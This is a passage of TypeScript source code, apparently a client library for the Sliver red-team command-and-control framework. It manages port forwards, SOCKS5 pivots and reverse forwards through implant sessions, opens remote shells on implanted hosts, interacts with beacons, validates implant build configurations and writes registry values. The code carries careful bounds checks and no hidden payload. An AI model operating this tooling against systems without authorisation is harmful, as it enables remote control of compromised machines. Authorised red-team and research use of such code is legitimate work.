    return Object.freeze([...this.managedPortForwards].sort((left, right) => left.id.localeCompare(right.id)));
  }

  /** Idempotently closes a client-owned local port forward by handle id. */
  stopPortForward(id: string): Promise<void> {
    const normalizedId = normalizeForwardingIdentifier(id, "Port forward id");
    return this.enqueueLifecycle(async () => {
      const forward = [...this.managedPortForwards].find((candidate) => candidate.id === normalizedId);
      await forward?.close();
    });
  }

  /** Starts a bounded local SOCKS5 listener multiplexed over one Sliver SOCKS stream. */
  startSocks5Proxy(
    sessionId: string,
    options: Socks5ProxyOptions,
    operation?: ForwardingOperationOptions,
  ): Promise<Socks5Proxy> {
    const normalizedSessionId = normalizeForwardingIdentifier(sessionId, "Session id");
    return this.enqueueLifecycle(async () => {
      if (!this.tunnels) throw new Error("SliverClient is not connected");
      const proxy = await startSocks5Proxy(
        {
          rpc: this.clientFor("tunnel-stream"),
          sessionId: normalizedSessionId,
          tunnelLeases: this.socksTunnelLeases,
        },
        options,
        operation,
      );
      this.managedSocks5Proxies.add(proxy);
      void proxy.closed.finally(() => this.managedSocks5Proxies.delete(proxy));
      return proxy;
    });
  }

  /** Returns an immutable snapshot of local SOCKS5 handles owned by this client. */
  listSocks5Proxies(): readonly Socks5Proxy[] {
    return Object.freeze([...this.managedSocks5Proxies].sort((left, right) => left.id.localeCompare(right.id)));
  }

  /** Idempotently closes a client-owned local SOCKS5 proxy by handle id. */
  stopSocks5Proxy(id: string): Promise<void> {
    const normalizedId = normalizeForwardingIdentifier(id, "SOCKS5 proxy id");
    return this.enqueueLifecycle(async () => {
      const proxy = [...this.managedSocks5Proxies].find((candidate) => candidate.id === normalizedId);
      await proxy?.close();
    });
  }

  /** Starts a server-owned reverse port forward and returns a reconnect-aware control handle. */
  startReversePortForward(
    sessionId: string,
    options: ReversePortForwardOptions,
    operation?: ForwardingOperationOptions,
  ): Promise<ReversePortForward> {
    const normalizedSessionId = normalizeForwardingIdentifier(sessionId, "Session id");
    return this.enqueueLifecycle(async () => {
      if (!this.isConnected) throw new Error("SliverClient is not connected");
      const forward = await createReversePortForward({
        rpc: this.rpc,
        sessionId: normalizedSessionId,
        options,
        operation,
        request: (timeoutSeconds: OperationTimeout) => this.sessionRequest(normalizedSessionId, timeoutSeconds),
        authorizeCreatedListenerCleanup: (candidate) =>
          !this.managedReversePortForwards.has(reversePortForwardKey(candidate)),
        callbacks: {
          refresh: (tracked, refreshOptions) => this.refreshManagedReversePortForward(tracked, refreshOptions),
          stop: (tracked) => this.stopManagedReversePortForward(tracked),
          onTerminal: (tracked) => {
            const key = reversePortForwardKey(tracked);
            if (this.managedReversePortForwards.get(key) === tracked) {
              this.managedReversePortForwards.delete(key);
            }
          },
        },
      });
      this.managedReversePortForwards.set(reversePortForwardKey(forward), forward);
      return forward;
    });
  }

  /** Lists the teamserver's authoritative reverse-port-forward inventory for a session. */
  listReversePortForwards(
    sessionId: string,
    operation?: ForwardingOperationOptions,
  ): Promise<readonly ReversePortForwardInfo[]> {
    const normalizedSessionId = normalizeForwardingIdentifier(sessionId, "Session id");
    return this.enqueueLifecycle(async () => {
      if (!this.isConnected) throw new Error("SliverClient is not connected");
      const listeners = await requestReversePortForwards(
        this.rpc,
        normalizedSessionId,
        (timeoutSeconds: OperationTimeout) => this.sessionRequest(normalizedSessionId, timeoutSeconds),
        operation,
      );
      return Object.freeze(listeners);
    });
  }

  /** Idempotently stops one remote listener, including compatibility-only legacy inventory. */
  stopReversePortForward(
    sessionId: string,
    listenerId: number,
    operation?: ForwardingOperationOptions,
  ): Promise<void> {
    const normalizedSessionId = normalizeForwardingIdentifier(sessionId, "Session id");
    return this.enqueueLifecycle(async () => {
      if (!this.isConnected) throw new Error("SliverClient is not connected");
      await requestStopReversePortForward(
        this.rpc,
        normalizedSessionId,
        listenerId,
        (timeoutSeconds: OperationTimeout) => this.sessionRequest(normalizedSessionId, timeoutSeconds),
        operation,
      );
      this.managedReversePortForwards.get(reversePortForwardKey({
        sessionId: normalizedSessionId,
        id: listenerId,
      }))?.markStopped();
    });
  }

  private refreshManagedReversePortForward(
    forward: ManagedReversePortForward,
    operation?: ForwardingOperationOptions,
  ): Promise<ReversePortForwardInfo | undefined> {
    return this.enqueueLifecycle(async () => {
      if (!this.isConnected) throw new Error("SliverClient is not connected");
      const listeners = await requestReversePortForwards(
        this.rpc,
        forward.sessionId,
        (timeoutSeconds: OperationTimeout) => this.sessionRequest(forward.sessionId, timeoutSeconds),
        operation,
      );
      const listener = listeners.find((candidate) => candidate.id === forward.id);
      // Reconcile while still inside the client's lifecycle queue. A close
      // queued behind this refresh must observe any identity loss before it can
      // dispatch a numeric listener-ID stop.
      forward.reconcile(listener);
      return listener;
    });
  }

  private stopManagedReversePortForward(forward: ManagedReversePortForward): Promise<void> {
    return this.enqueueLifecycle(async () => {
      if (
        this.managedReversePortForwards.get(reversePortForwardKey(forward)) !== forward
        || forward.state.status === "lost"
        || forward.state.status === "stopped"
      ) return;
      if (!this.isConnected) throw new Error("SliverClient is not connected");
      await requestStopReversePortForward(
        this.rpc,
        forward.sessionId,
        forward.id,
        (timeoutSeconds: OperationTimeout) => this.sessionRequest(forward.sessionId, timeoutSeconds),
      );
    });
  }

  private async reconcileManagedReversePortForwards(operation?: ForwardingOperationOptions): Promise<void> {
    const bySession = new Map<string, ManagedReversePortForward[]>();
    for (const forward of this.managedReversePortForwards.values()) {
      const forwards = bySession.get(forward.sessionId) ?? [];
      forwards.push(forward);
      bySession.set(forward.sessionId, forwards);
    }
    await Promise.all([...bySession].map(async ([sessionId, forwards]) => {
      try {
        const listeners = await requestReversePortForwards(
          this.rpc,
          sessionId,
          (timeoutSeconds: OperationTimeout) => this.sessionRequest(sessionId, timeoutSeconds),
          operation,
        );
        const byId = new Map(listeners.map((listener) => [listener.id, listener]));
        for (const forward of forwards) forward.reconcile(byId.get(forward.id));
      } catch {
        for (const forward of forwards) forward.markDetached("control-error");
      }
    }));
  }

  /**
   * Opens a session shell through the bounded tunnel stream. Standalone
   * callers receive this RPC-capable handle directly; applications with an
   * untrusted renderer must keep it behind their own narrow process boundary.
   */
  async startShellSession(
    sessionId: string,
    options: ShellSessionOptions,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<ShellSessionHandle> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.startShellSessionOperation(sessionId, options, {
      timeoutSeconds: operationTimeoutSeconds(timeoutSeconds), signal,
    }), (handle) => handle.close());
  }

  private async startShellSessionOperation(
    sessionId: string,
    options: ShellSessionOptions,
    timeoutSeconds: OperationTimeout,
  ): Promise<ShellSessionHandle> {
    assertNonEmptyString(sessionId, "Session id");
    if (!options || typeof options !== "object") throw new Error("Shell options are required");
    assertNonEmptyString(options.path, "Shell path");
    if (typeof options.pty !== "boolean") throw new Error("Shell PTY flag must be a boolean");
    const rows = shellTerminalDimension(options.rows, "Shell rows");
    const cols = shellTerminalDimension(options.cols, "Shell columns");
    const outputBufferBytes = shellOutputBufferBytes(options.outputBufferBytes);
    const request = this.sessionRequest(sessionId, timeoutSeconds);

    const tunnels = this.tunnels;
    if (!tunnels) throw new Error("SliverClient is not connected");

    let tunnelId = "";
    let tunnelManagerOwned = false;
    let lifecycle: "starting" | "open" | "closing" | "closed" = "starting";
    let closePromise: Promise<void> | null = null;
    let writeTail: Promise<void> = Promise.resolve();
    let pendingWriteOperations = 0;
    let pendingWriteBytes = 0;
    let resolveRemoteClosed: (() => void) | undefined;
    const remoteClosed = new Promise<void>((resolve) => {
      resolveRemoteClosed = resolve;
    });

    const bestEffortRemoteClose = async (): Promise<void> => {
      if (!tunnelManagerOwned || !tunnelId) return;
      await withTimeoutSignal(5, (signal) =>
        this.rpc.closeTunnel({ TunnelID: tunnelId, SessionID: sessionId }, { signal }),
      ).catch(() => undefined);
    };

    const sendGracefulExit = async (): Promise<void> => {
      await writeTail.catch(() => undefined);
      for (const command of ["exit\n", "logout\n"] as const) {
        const bytes = Buffer.from(command);
        try {
          await tunnels.send({
            TunnelID: tunnelId,
            SessionID: sessionId,
            Data: bytes,
          });
        } catch {
          return;
        } finally {
          bytes.fill(0);
        }
      }
    };

    const boundedGracefulExit = async (): Promise<void> => {
      let timer: ReturnType<typeof setTimeout> | undefined;
      try {
        await Promise.race([
          (async () => {
            await sendGracefulExit();
            // TunnelManager.send() resolves when the gRPC request stream pulls
            // a frame, not when the implant consumes it. Hold CloseTunnel long
            // enough for the exact remote EOF so it cannot overtake exit/logout.
            await remoteClosed;
          })(),
          new Promise<void>((resolve) => {
            timer = setTimeout(resolve, SHELL_GRACEFUL_CLOSE_TIMEOUT_MILLISECONDS);
            timer.unref?.();
          }),
        ]);
      } finally {
        if (timer) clearTimeout(timer);
      }
    };

    const closeManagedTunnel = (requestGracefulExit = false): Promise<void> => {
      if (closePromise) return closePromise;
      lifecycle = "closing";
      closePromise = (async () => {
        if (requestGracefulExit && tunnelManagerOwned && tunnelId) await boundedGracefulExit();
        if (tunnelManagerOwned && tunnelId) tunnels.cancelTunnel(tunnelId);
        await bestEffortRemoteClose();
      })().finally(() => {
          lifecycle = "closed";
        });
      return closePromise;
    };

    try {
      // The public startup deadline settles promptly while this continuation
      // retains ownership of a late creation result for cleanup.
      const created = await this.rpc.createTunnel(
        { SessionID: sessionId }, { signal: operationOptions(timeoutSeconds).signal },
      );
      tunnelId = created.TunnelID.trim();
      if (!tunnelId) throw new Error("Missing tunnel id");
      if (created.SessionID && created.SessionID !== sessionId) throw new Error("Mismatched shell session");

      const output = tunnels.openOutput(tunnelId, {
        maxBufferedBytes: outputBufferBytes,
        onClosed: () => {
          lifecycle = "closed";
          resolveRemoteClosed?.();
          closePromise ??= Promise.resolve();
        },
        onFailure: () => {
          void closeManagedTunnel();
        },
      });
      tunnelManagerOwned = true;

      // Await the server's ownership acknowledgement under the shared startup
      // deadline before opening the shell on another HTTP/2 stream.
      await tunnels.bind(tunnelId, sessionId, operationOptions(timeoutSeconds).signal);

      const shell = await withTimeoutSignal(timeoutSeconds, (signal) =>
        this.rpc.shell(
          {
            Path: options.path,
            EnablePTY: options.pty,
            Pid: 0,
            Rows: rows,
            Cols: cols,
            TunnelID: tunnelId,
            Request: request,
          },
          { signal },
        ),
      );
      if (shell.Response?.Err) throw new Error("Shell rejected");
      // A force-terminate action is exposed only for this exact child PID.
      // Never mint that authority for process-group/idle/kernel sentinel IDs.
      if (!Number.isSafeInteger(shell.Pid) || shell.Pid <= 1 || shell.Pid > 0x7fff_ffff) {
        throw new Error("Invalid shell pid");
      }
      if (shell.TunnelID && shell.TunnelID !== tunnelId) throw new Error("Mismatched shell tunnel");
      if (lifecycle !== "starting") throw new Error("Shell closed during startup");
      lifecycle = "open";

      const ensureOpen = (): void => {
        if (lifecycle !== "open") throw new Error("Shell session is closed");
      };
      const ensureNotClosed = (): void => {
        if (lifecycle === "closed") throw new Error("Shell session is closed");
      };

      return {
        id: tunnelId,
        pid: shell.Pid,
        path: options.path,
        ptyRequested: options.pty,
        output,
        write: async (chunk) => {
          ensureOpen();
          const bytes = shellWriteBytes(chunk);
          const writeCost = Math.max(bytes.length, 1);
          if (
            pendingWriteOperations >= SHELL_WRITE_MAX_PENDING_OPERATIONS
            || pendingWriteBytes + writeCost > SHELL_WRITE_MAX_BYTES
          ) {
            bytes.fill(0);
            throw new Error("Shell write exceeded its bounded queue");
          }
          pendingWriteOperations += 1;
          pendingWriteBytes += writeCost;
          const operation = writeTail.then(async () => {
            ensureNotClosed();
            try {
              for (let offset = 0; offset < bytes.length; offset += TUNNEL_STREAM_MAX_PAYLOAD_BYTES) {
                ensureNotClosed();
                await tunnels.send({
                  TunnelID: tunnelId,
                  SessionID: sessionId,
                  Data: bytes.subarray(offset, offset + TUNNEL_STREAM_MAX_PAYLOAD_BYTES),
                });
              }
            } catch {
              throw new Error("Unable to write to shell session");
            }
          }).finally(() => {
            bytes.fill(0);
            pendingWriteOperations -= 1;
            pendingWriteBytes -= writeCost;
          });
          writeTail = operation.catch(() => undefined);
          return operation;
        },
        resize: async (nextRows, nextCols) => {
          ensureOpen();
          if (!options.pty) throw new Error("Shell resize requires a PTY");
          const validatedRows = shellTerminalDimension(nextRows, "Shell rows");
          const validatedCols = shellTerminalDimension(nextCols, "Shell columns");
          try {
            await withTimeoutSignal(timeoutSeconds, (signal) =>
              this.rpc.shellResize(
                {
                  Rows: validatedRows,
                  Cols: validatedCols,
                  TunnelID: tunnelId,
                  Request: this.sessionRequest(sessionId, timeoutSeconds),
                },
                { signal },
              ),
            );
          } catch {
            throw new Error("Unable to resize shell session");
          }
        },
        close: () => closeManagedTunnel(true),
      };
    } catch (error) {
      // The Shell RPC can lose its response after the implant has already
      // spawned the child. Once a tunnel exists, mirror the canonical client
      // and attempt a bounded graceful exit before revoking the transport.
      await closeManagedTunnel(tunnelManagerOwned && Boolean(tunnelId));
      if (error instanceof OperationAbortedError || error instanceof OperationTimeoutError) throw error;
      throw new Error("Unable to start shell session");
    }
  }

  interactSession(sessionId: string): InteractiveSession {
    if (!this.tunnels) {
      throw new Error("SliverClient is not connected");
    }
    const responseArtifactRpc = this.rpcClients["workbench-artifact"] ?? this.artifactRpc;
    return new InteractiveSession(this.rpc, this.artifactRpc, responseArtifactRpc, this.tunnels, sessionId);
  }

  interactBeacon(beaconId: string): InteractiveBeacon {
    return new InteractiveBeacon(this.rpc, this.artifactRpc, this.taskContentRpc, this.taskResult$, beaconId);
  }

  async rmBeacon(beaconId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<void> {
    await withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.rmBeacon({ ID: beaconId }, { signal }));
  }
}

function assertBuildProfileYAML(yaml: string): void {
  assertNonEmptyString(yaml, "Build profile YAML");
  if (Buffer.byteLength(yaml, "utf8") > 1024 * 1024) {
    throw new RangeError("Build profile YAML must not exceed 1 MiB");
  }
}

function assertNonEmptyString(value: string, label: string): void {
  if (typeof value !== "string" || !value.trim()) throw new Error(`${label} must not be empty`);
}

function checkedNativeExtensionName(name: string): string {
  if (typeof name !== "string" || name.length > 128 || !/^[A-Za-z0-9][A-Za-z0-9_.-]*$/.test(name)) {
    throw new Error("Native extension name is invalid");
  }
  return name;
}

function checkedNativeExtensionInit(init: string | undefined): string {
  if (init === undefined || init === "") return "";
  if (typeof init !== "string" || init.length > 128 || !/^[A-Za-z_][A-Za-z0-9_]*$/.test(init)) {
    throw new Error("Native extension init export is invalid");
  }
  return init;
}

function normalizeForwardingIdentifier(value: string, label: string): string {
  assertNonEmptyString(value, label);
  return value.trim();
}

function reversePortForwardKey(value: { readonly sessionId: string; readonly id: number }): string {
  return `${value.sessionId}\u0000${value.id}`;
}

function assertBoundedString(value: string, label: string, maxCharacters: number): void {
  if (typeof value !== "string") throw new Error(`${label} must be a string`);
  if (value.length > maxCharacters) {
    throw new Error(`${label} must not exceed ${maxCharacters} characters`);
  }
}

function assertBoundedNonEmptyString(value: string, label: string, maxCharacters: number): void {
  assertNonEmptyString(value, label);
  assertBoundedString(value, label, maxCharacters);
}

function assertCredentialSecret(value: string, label: string): void {
  if (typeof value !== "string") throw new Error(`${label} must be a string`);
  if (Buffer.byteLength(value, "utf8") > CREDENTIAL_SECRET_MAX_BYTES) {
    throw new Error(`${label} must not exceed ${CREDENTIAL_SECRET_MAX_BYTES} bytes`);
  }
}

function boundedUint32(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value < 0 || value > 0xffff_ffff) {
    throw new Error(`${label} must be an unsigned 32-bit integer`);
  }
  return value;
}

function boundedInt32(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value < 0 || value > 0x7fff_ffff) {
    throw new Error(`${label} must be a non-negative 32-bit integer`);
  }
  return value;
}

function boundedPort(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value < 1 || value > 65_535) {
    throw new Error(`${label} must be between 1 and 65535`);
  }
  return value;
}

function m4StringArray(values: string[] | undefined): string[] {
  if (values === undefined) return [];
  if (!Array.isArray(values) || values.some((value) => typeof value !== "string")) {
    throw new Error("Arguments must be an array of strings");
  }
  return [...values];
}

function m4Environment(env: Readonly<Record<string, string>> | undefined): Record<string, string> {
  if (env === undefined) return {};
  const result: Record<string, string> = {};
  for (const [name, value] of Object.entries(env)) {
    assertNonEmptyString(name, "Environment variable name");
    if (typeof value !== "string") throw new Error("Environment variable values must be strings");
    result[name] = value;
  }
  return result;
}

function m4ArtifactCopy(data: Buffer | undefined, label: string): Buffer {
  if (data === undefined) return Buffer.alloc(0);
  if (!Buffer.isBuffer(data)) throw new Error(`${label} must be bytes`);
  assertBoundedArtifact(data, label);
  return Buffer.from(data);
}

function m4SecretCopy(data: Buffer | undefined, label: string): Buffer {
  if (data === undefined) return Buffer.alloc(0);
  if (!Buffer.isBuffer(data)) throw new Error(`${label} must be bytes`);
  if (data.length > M4_SECRET_MAX_PAYLOAD_BYTES) {
    throw new Error(`${label} exceeds the ${M4_SECRET_MAX_PAYLOAD_BYTES}-byte secret limit`);
  }
  return Buffer.from(data);
}

class ProtobufSizeWriter {
  byteLength = 0;

  constructor(private readonly parent?: ProtobufSizeWriter) {}

  private add(bytes: number): void {
    this.byteLength += bytes;
    if (this.byteLength > M4_IMPLANT_CONFIG_MAX_BYTES) {
      throw new Error(`Implant configuration exceeds the ${M4_IMPLANT_CONFIG_MAX_BYTES}-byte target-operation limit`);
    }
  }

  private addUnsigned(value: bigint): void {
    do {
      this.add(1);
      value >>= 7n;
    } while (value !== 0n);
  }

  uint32(value: number): this {
    this.addUnsigned(BigInt(value >>> 0));
    return this;
  }

  int32(value: number): this {
    if (value < 0) this.add(10);
    else this.addUnsigned(BigInt(value >>> 0));
    return this;
  }

  int64(value: string | number | bigint): this {
    const integer = BigInt(value);
    if (integer < 0n) this.add(10);
    else this.addUnsigned(integer);
    return this;
  }

  bool(_value: boolean): this {
    this.add(1);
    return this;
  }

  string(value: string): this {
    const length = Buffer.byteLength(value);
    this.addUnsigned(BigInt(length));
    this.add(length);
    return this;
  }

  bytes(value: Uint8Array): this {
    this.addUnsigned(BigInt(value.byteLength));
    this.add(value.byteLength);
    return this;
  }

  fork(): ProtobufSizeWriter {
    return new ProtobufSizeWriter(this);
  }

  join(): ProtobufSizeWriter {
    if (!this.parent) throw new Error("Cannot join a root protobuf size writer");
    this.parent.addUnsigned(BigInt(this.byteLength));
    this.parent.add(this.byteLength);
    return this.parent;
  }
}

function assertM4RepeatedField(value: unknown, label: string, maxItems: number): asserts value is unknown[] {
  if (!Array.isArray(value)) throw new Error(`${label} must be an array`);
  if (value.length > maxItems) throw new Error(`${label} must not contain more than ${maxItems} items`);
}

function m4ImplantConfig(config: ImplantConfig): { value: ImplantConfig; dispose: () => void } {
  if (!config || typeof config !== "object") throw new Error("Implant configuration is required");
  assertM4RepeatedField(config.Assets, "Implant configuration assets", M4_IMPLANT_CONFIG_MAX_ASSETS);
  assertM4RepeatedField(config.C2, "Implant configuration C2 endpoints", M4_IMPLANT_CONFIG_MAX_C2);
  assertM4RepeatedField(
    config.CanaryDomains,
    "Implant configuration canary domains",
    M4_IMPLANT_CONFIG_MAX_CANARY_DOMAINS,
  );
  assertM4RepeatedField(config.exports, "Implant configuration exports", M4_IMPLANT_CONFIG_MAX_EXPORTS);
  assertM4RepeatedField(
    config.TrafficEncoders,
    "Implant configuration traffic encoders",
    M4_IMPLANT_CONFIG_MAX_TRAFFIC_ENCODERS,
  );

  for (const [index, asset] of config.Assets.entries()) {
    if (!asset || typeof asset !== "object" || !Buffer.isBuffer(asset.Data)) {
      throw new Error(`Implant configuration asset ${index + 1} must contain bytes`);
    }
  }

  const preflightValue: ImplantConfig = {
    ...config,
    ImplantBuilds: [],
    HTTPC2ConfigName: config.HTTPC2ConfigName || "default",
  };
  const preflight = new ProtobufSizeWriter();
  ImplantConfig.encode(
    preflightValue,
    preflight as unknown as Parameters<typeof ImplantConfig.encode>[1],
  );
  if (preflight.byteLength > M4_IMPLANT_CONFIG_MAX_BYTES) {
    throw new Error(`Implant configuration exceeds the ${M4_IMPLANT_CONFIG_MAX_BYTES}-byte target-operation limit`);
  }

  const assets: ImplantConfig["Assets"] = [];
  const dispose = () => {
    for (const asset of assets) asset.Data.fill(0);
  };

  try {
    for (const asset of config.Assets) {
      assets.push({ ...asset, Data: Buffer.from(asset.Data) });
    }

    const value: ImplantConfig = {
      ...config,
      // ImplantBuilds contains server-generated key material and historical
      // build metadata. It is not generation input and must not cross these
      // target-operation RPCs.
      ImplantBuilds: [],
      C2: config.C2.map((c2) => ({ ...c2 })),
      CanaryDomains: [...config.CanaryDomains],
      exports: [...config.exports],
      ShellcodeConfig: config.ShellcodeConfig === undefined ? undefined : { ...config.ShellcodeConfig },
      TrafficEncoders: [...config.TrafficEncoders],
      Assets: assets,
      HTTPC2ConfigName: config.HTTPC2ConfigName || "default",
    };

    const encoded = ImplantConfig.encode(value).finish();
    try {
      if (encoded.byteLength !== preflight.byteLength) {
        throw new Error("Implant configuration protobuf size changed while taking ownership");
      }
    } finally {
      encoded.fill(0);
    }

    return { value, dispose };
  } catch (error) {
    dispose();
    throw error;
  }
}

function isWindowsLogonType(value: number): value is WindowsLogonType {
  return value === 2 || value === 3 || value === 4 || value === 5 || value === 7 || value === 8 || value === 9;
}

function shellTerminalDimension(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value < 1 || value > SHELL_TERMINAL_DIMENSION_MAX) {
    throw new Error(`${label} must be between 1 and ${SHELL_TERMINAL_DIMENSION_MAX}`);
  }
  return value;
}

function shellOutputBufferBytes(value: number | undefined): number {
  if (value === undefined) return SHELL_OUTPUT_BUFFER_DEFAULT_BYTES;
  if (!Number.isSafeInteger(value) || value < 1) {
    throw new Error("Shell output buffer must be a positive safe integer");
  }
  return Math.min(value, SHELL_OUTPUT_BUFFER_MAX_BYTES);
}

function shellWriteBytes(value: Uint8Array | string): Buffer {
  if (typeof value === "string") {
    if (Buffer.byteLength(value) > SHELL_WRITE_MAX_BYTES) {
      throw new Error(`Shell write must not exceed ${SHELL_WRITE_MAX_BYTES} bytes`);
    }
    return Buffer.from(value);
  }
  if (!(value instanceof Uint8Array)) throw new Error("Shell write must be bytes or text");
  if (value.byteLength > SHELL_WRITE_MAX_BYTES) {
    throw new Error(`Shell write must not exceed ${SHELL_WRITE_MAX_BYTES} bytes`);
  }
  return Buffer.from(value);
}

function boundedNonNegativeInteger(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value < 0) {
    throw new Error(`${label} must be a non-negative safe integer`);
  }
  return value;
}

function boundedPositiveInteger(value: number, label: string): number {
  if (!Number.isSafeInteger(value) || value <= 0) {
    throw new Error(`${label} must be a positive safe integer`);
  }
  return value;
}

function boundedPositiveInt32(value: number, label: string): number {
  const integer = boundedPositiveInteger(value, label);
  if (integer > 2_147_483_647) {
    throw new Error(`${label} must not exceed 2147483647`);
  }
  return integer;
}

function boundedNonNegativeInt32(value: number, label: string): number {
  const integer = boundedNonNegativeInteger(value, label);
  if (integer > 2_147_483_647) {
    throw new Error(`${label} must not exceed 2147483647`);
  }
  return integer;
}

function boundedArtifactByteCount(value = WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES): number {
  const bytes = boundedPositiveInteger(value, "Artifact byte limit");
  if (bytes > WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES) {
    throw new Error(`Artifact byte limit exceeds ${WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES} bytes`);
  }
  return bytes;
}

function assertBoundedArtifact(data: Buffer, label: string, maxBytes = WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES): void {
  const boundedMaxBytes = boundedArtifactByteCount(maxBytes);
  if (data.length > boundedMaxBytes) {
    throw new Error(`${label} exceeds the ${boundedMaxBytes}-byte workbench limit`);
  }
}

function assertImplantResponse(error: string | undefined, label: string): void {
  if (error) throw new Error(`${label} was rejected by the target`);
}

async function decodeBoundedArtifact(
  data: Buffer,
  encoder: string,
  maxBytes: number,
  label: string,
): Promise<Buffer> {
  const boundedMaxBytes = boundedArtifactByteCount(maxBytes);
  if (encoder === "") {
    assertBoundedArtifact(data, label, boundedMaxBytes);
    return data;
  }
  return decodeBoundedEncodedBytes(data, encoder, boundedMaxBytes, label);
}

async function decodeBoundedEncodedBytes(
  data: Buffer,
  encoder: string,
  maxBytes: number,
  label: string,
): Promise<Buffer> {
  const boundedMaxBytes = boundedPositiveInteger(maxBytes, `${label} decoded byte limit`);
  if (encoder === "") {
    if (data.length > boundedMaxBytes) {
      data.fill(0);
      throw new Error(`${label} exceeds the ${boundedMaxBytes}-byte decoded limit`);
    }
    return data;
  }
  if (encoder !== "gzip") {
    data.fill(0);
    throw new Error(`${label} uses an unsupported artifact encoding`);
  }

  let decoded: Buffer | undefined;
  try {
    decoded = await gunzipBounded(data, boundedMaxBytes);
    return decoded;
  } catch (error) {
    decoded?.fill(0);
    throw new Error(`${label} exceeds the ${boundedMaxBytes}-byte decoded limit or is invalid gzip`);
  } finally {
    data.fill(0);
  }
}

function gunzipBounded(data: Buffer, maxOutputLength: number): Promise<Buffer> {
  return new Promise((resolve, reject) => {
    const decoder = createGunzip();
    const chunks: Buffer[] = [];
    let decodedBytes = 0;
    let settled = false;

    const clearChunks = () => {
      for (const chunk of chunks.splice(0, chunks.length)) chunk.fill(0);
      decodedBytes = 0;
    };
    const fail = (error: unknown) => {
      if (settled) return;
      settled = true;
      clearChunks();
      decoder.destroy();
      reject(error);
    };

    decoder.on("data", (value: Buffer) => {
      if (settled) {
        value.fill(0);
        return;
      }
      if (value.length > maxOutputLength - decodedBytes) {
        value.fill(0);
        fail(new Error("Decoded gzip output exceeds its reviewed limit"));
        return;
      }
      chunks.push(value);
      decodedBytes += value.length;
    });
    decoder.once("error", fail);
    decoder.once("end", () => {
      if (settled) return;
      settled = true;
      try {
        const result = Buffer.concat(chunks, decodedBytes);
        clearChunks();
        resolve(result);
      } catch (error) {
        clearChunks();
        reject(error);
      }
    });
    decoder.once("close", () => {
      if (!settled) fail(new Error("Gzip decoder closed before completing"));
    });

    try {
      decoder.end(data);
    } catch (error) {
      fail(error);
    }
  });
}

function registryWriteFields(value: SessionRegistryWriteValue): {
  StringValue: string;
  ByteValue: Buffer;
  DWordValue: number;
  QWordValue: string;
  Type: RegistryType;
} {
  switch (value.type) {
    case "binary":
      if (!Buffer.isBuffer(value.value)) throw new Error("Registry binary value must be bytes");
      if (value.value.length > REGISTRY_VALUE_MAX_BYTES) {
        throw new Error(`Registry binary value exceeds the ${REGISTRY_VALUE_MAX_BYTES}-byte control limit`);
      }
      return {
        StringValue: "",
        ByteValue: Buffer.from(value.value),
        DWordValue: 0,
        QWordValue: "0",
        Type: RegistryType.Binary,
      };
    case "string":
      if (typeof value.value !== "string") throw new Error("Registry string value must be text");
      if (Buffer.byteLength(value.value) > REGISTRY_VALUE_MAX_BYTES) {
        throw new Error(`Registry string value exceeds the ${REGISTRY_VALUE_MAX_BYTES}-byte control limit`);
      }
      return {
        StringValue: value.value,
        ByteValue: Buffer.alloc(0),
        DWordValue: 0,
        QWordValue: "0",
        Type: RegistryType.String,
      };
    case "dword":
      if (!Number.isInteger(value.value) || value.value < 0 || value.value > 0xffff_ffff) {
        throw new Error("Registry DWORD value must be an unsigned 32-bit integer");
      }
      return {
        StringValue: "",
        ByteValue: Buffer.alloc(0),
        DWordValue: value.value,
        QWordValue: "0",
        Type: RegistryType.DWORD,
      };
    case "qword":
      if (!/^\d+$/u.test(value.value) || BigInt(value.value) > 0xffff_ffff_ffff_ffffn) {
        throw new Error("Registry QWORD value must be an unsigned 64-bit decimal integer");
      }
      return {
        StringValue: "",
        ByteValue: Buffer.alloc(0),
        DWordValue: 0,
        QWordValue: value.value,
        Type: RegistryType.QWORD,
      };
  }
}

function errorMessage(error: unknown): string {
  return error instanceof Error ? error.message : String(error);
}

function abortableDelay(delayMs: number, signal: AbortSignal): Promise<void> {
  if (signal.aborted) return Promise.resolve();

  return new Promise((resolve) => {
    const timer = setTimeout(done, delayMs);

    function done() {
      clearTimeout(timer);
      signal.removeEventListener("abort", done);
      resolve();
    }

    signal.addEventListener("abort", done, { once: true });
  });
}

async function waitForBeaconTaskContent(
  taskResult$: Observable<Event>,
  taskContentRpc: SliverRPCClient,
  taskId: string,
  timeoutSeconds: OperationTimeout,
): Promise<BeaconTask> {
  return withTimeoutSignal(timeoutSeconds, (signal) => waitForBeaconTaskContentWithSignal(
    taskResult$, taskContentRpc, taskId, operationTimeoutSeconds(timeoutSeconds), signal,
  )).catch((error: unknown) => {
    if (error instanceof OperationTimeoutError) throw new Error(`Timeout waiting for beacon task result: ${taskId}`);
    throw error;
  });
}

async function waitForBeaconTaskContentWithSignal(
  taskResult$: Observable<Event>,
  taskContentRpc: SliverRPCClient,
  taskId: string,
  validatedTimeoutSeconds: number,
  signal: AbortSignal,
): Promise<BeaconTask> {
  return new Promise<BeaconTask>((resolve, reject) => {
    let settled = false;
    let unsubscribePending = false;
    let sub: { unsubscribe(): void } | undefined;
    let refreshPending = true;
    let refreshing = false;
    let pollTimer: ReturnType<typeof setInterval> | undefined;
    const controller = new AbortController();
    const deadlineTimer = validatedTimeoutSeconds === 0
      ? undefined
      : setTimeout(() => {
          finish(() => reject(new Error(`Timeout waiting for beacon task result: ${taskId}`)));
        }, validatedTimeoutSeconds * 1_000);

    const finish = (settle: () => void) => {
      if (settled) return;
      settled = true;
      signal.removeEventListener("abort", onAbort);
      if (deadlineTimer !== undefined) clearTimeout(deadlineTimer);
      if (pollTimer !== undefined) clearInterval(pollTimer);
      controller.abort();
      if (sub) {
        sub.unsubscribe();
      } else {
        unsubscribePending = true;
      }
      settle();
    };

    const onAbort = () => finish(() => reject(signal.reason));
